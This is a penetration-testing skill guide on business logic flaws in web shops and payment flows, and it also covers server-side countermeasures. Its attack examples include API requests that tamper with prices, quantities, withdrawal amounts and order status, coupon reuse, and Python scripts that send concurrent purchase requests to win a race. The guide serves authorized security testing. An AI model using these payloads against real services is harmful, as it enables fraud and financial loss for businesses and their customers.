---
name: business-logic-testing
description: "Professional techniques and methodology for business logic vulnerability testing."
metadata:
  version: "1.0.0"
  tags: [penetration-testing, red-team]
---

# Business Logic Vulnerability Testing

## Overview

Business logic vulnerabilities are design flaws in an application's business processing flows that can lead to unauthorized operations, data tampering, financial loss, and more. This skill provides methods for detecting, exploiting, and preventing business logic vulnerabilities.

## Vulnerability Types

### 1. Workflow Bypass

**Skip verification steps:**
- Access the final step directly
- Modify the order of steps
- Execute steps repeatedly

### 2. Price Manipulation

**Negative prices:**
- Enter a negative amount
- Causes account balance to increase

**Price tampering:**
- Modify the front-end price
- Modify the price in API requests

### 3. Quantity Limit Bypass

**Negative quantities:**
- Enter a negative number
- May cause inventory to increase

**Exceeding limits:**
- Modify the quantity limit
- Bypass via batch operations

### 4. Race Conditions

**Concurrent requests:**
- Send multiple requests simultaneously
- Bypass single-use limits

### 5. State Manipulation

**State rollback:**
- Change a completed order back to pending payment
- Modify order status

## Testing Methods

### 1. Workflow Analysis

**Identify business flows:**
- Registration flow
- Purchase flow
- Withdrawal flow
- Review flow

**Test step skipping:**
```
Normal flow: Step 1 → Step 2 → Step 3
Test: Access Step 3 directly
Test: Step 1 → Step 3 (skip Step 2)
```

### 2. Parameter Tampering

**Modify key parameters:**
```http
POST /api/purchase
{
  "product_id": 123,
  "quantity": 1,
  "price": 100.00  # Change to 0.01
}
```

**Negative number testing:**
```json
{
  "quantity": -1,
  "price": -100.00
}
```

### 3. Concurrency Testing

**Send requests simultaneously:**
```python
import threading
import requests

def purchase():
    requests.post('https://target.com/api/purchase', 
                  json={'product_id': 123, 'quantity': 1})

# Send 10 requests simultaneously
for i in range(10):
    threading.Thread(target=purchase).start()
```

### 4. State Modification

**Modify order status:**
```http
PATCH /api/order/123
{
  "status": "completed"  # Change to completed
}
```

**Roll back status:**
```http
PATCH /api/order/123
{
  "status": "pending"  # Roll back from completed to pending payment
}
```

## Exploitation Techniques

### Price Manipulation

**Negative prices:**
```json
{
  "product_id": 123,
  "price": -100.00,
  "quantity": 1
}
```

**Modify front-end price:**
```javascript
// Front-end code
const price = 100.00;

// Change to
const price = 0.01;
```

**API price modification:**
```http
POST /api/checkout
{
  "items": [
    {
      "product_id": 123,
      "price": 0.01,  # Original price 100.00
      "quantity": 1
    }
  ]
}
```

### Quantity Limit Bypass

**Negative quantities:**
```json
{
  "product_id": 123,
  "quantity": -10  # May cause inventory to increase
}
```

**Exceeding limits:**
```json
{
  "product_id": 123,
  "quantity": 999999  # Exceeds single-purchase limit
}
```

### Coupon Abuse

**Repeated use:**
```http
POST /api/checkout
{
  "coupon": "DISCOUNT50",
  "items": [...]
}

# Reuse the same coupon
```

**Unactivated coupons:**
```http
POST /api/checkout
{
  "coupon": "EXPIRED_COUPON",  # Use an expired coupon
  "items": [...]
}
```

### Withdrawal Vulnerabilities

**Negative withdrawal:**
```json
{
  "amount": -1000.00  # May cause account balance to increase
}
```

**Exceeding balance:**
```json
{
  "amount": 999999.00  # Exceeds account balance
}
```

### Race Conditions

**Concurrent purchases:**
```python
import threading
import requests

def buy():
    requests.post('https://target.com/api/purchase',
                  json={'product_id': 123, 'quantity': 1})

# Flash sale, concurrent requests
for i in range(100):
    threading.Thread(target=buy).start()
```

## Bypass Techniques

### Front-end Validation Bypass

**Call the API directly:**
- Bypass front-end JavaScript validation
- Send API requests directly

**Modify requests:**
- Intercept with Burp Suite
- Modify parameters and resend

### Status Code Analysis

**Observe responses:**
- 200 OK - Possibly successful
- 400 Bad Request - Parameter error
- 403 Forbidden - Insufficient permissions
- 500 Internal Server Error - Server error

### Error Message Exploitation

**Obtain information from error messages:**
```
Error: "Insufficient balance, current balance: 100.00"
→ Account balance information can be obtained
```

## Tool Usage

### Burp Suite

**Using Repeater:**
1. Intercept business requests
2. Modify key parameters
3. Observe responses

**Using Intruder:**
1. Mark parameters
2. Use a payload list
3. Batch testing

### Custom Scripts

```python
import requests
import json

def test_price_manipulation():
    # Test price manipulation
    for price in [0.01, -100, 0, 999999]:
        data = {
            "product_id": 123,
            "price": price,
            "quantity": 1
        }
        response = requests.post('https://target.com/api/purchase',
                                json=data)
        print(f"Price {price}: {response.status_code}")

test_price_manipulation()
```

## Verification and Reporting

### Verification Steps

1. Confirm that business logic restrictions can be bypassed
2. Verify that unauthorized operations can be performed
3. Assess impact (financial loss, data tampering, etc.)
4. Record a complete POC

### Report Key Points

- Vulnerability location and business flow
- Executable unauthorized operations
- Complete exploitation steps and PoC
- Remediation recommendations (server-side validation, business rule checks, etc.)

## Countermeasures

### Recommended Solutions

1. **Server-side Validation**
   ```python
   def process_purchase(product_id, quantity, price):
       # Get the real price from the database
       real_price = db.get_product_price(product_id)
       
       # Validate price
       if price != real_price:
           raise ValueError("Price mismatch")
       
       # Validate quantity
       if quantity <= 0:
           raise ValueError("Invalid quantity")
       
       # Process purchase
       process_order(product_id, quantity, real_price)
   ```

2. **State Machine Validation**
   ```python
   class OrderState:
       PENDING = "pending"
       PAID = "paid"
       SHIPPED = "shipped"
       COMPLETED = "completed"
       
       TRANSITIONS = {
           PENDING: [PAID],
           PAID: [SHIPPED],
           SHIPPED: [COMPLETED]
       }
       
       def can_transition(self, from_state, to_state):
           return to_state in self.TRANSITIONS.get(from_state, [])
   ```

3. **Concurrency Control**
   ```python
   import threading
   
   lock = threading.Lock()
   
   def process_order(order_id):
       with lock:
           # Check order status
           order = db.get_order(order_id)
           if order.status != 'pending':
               raise ValueError("Order already processed")
           
           # Process order
           process(order)
   ```

4. **Business Rule Validation**
   ```python
   def validate_business_rules(order):
       # Validate quantity limit
       if order.quantity > MAX_QUANTITY:
           raise ValueError("Quantity exceeds limit")
       
       # Validate price range
       if order.price <= 0:
           raise ValueError("Invalid price")
       
       # Validate inventory
       if order.quantity > get_stock(order.product_id):
           raise ValueError("Insufficient stock")
   ```

5. **Audit Logs**
   ```python
   def log_business_action(user_id, action, details):
       log_entry = {
           "user_id": user_id,
           "action": action,
           "details": details,
           "timestamp": datetime.now()
       }
       db.log_action(log_entry)
   ```

## Notes

- Perform only in authorized testing environments
- Avoid actual impact on business operations
- Note differences between business flows
- Pay attention to data consistency during testing
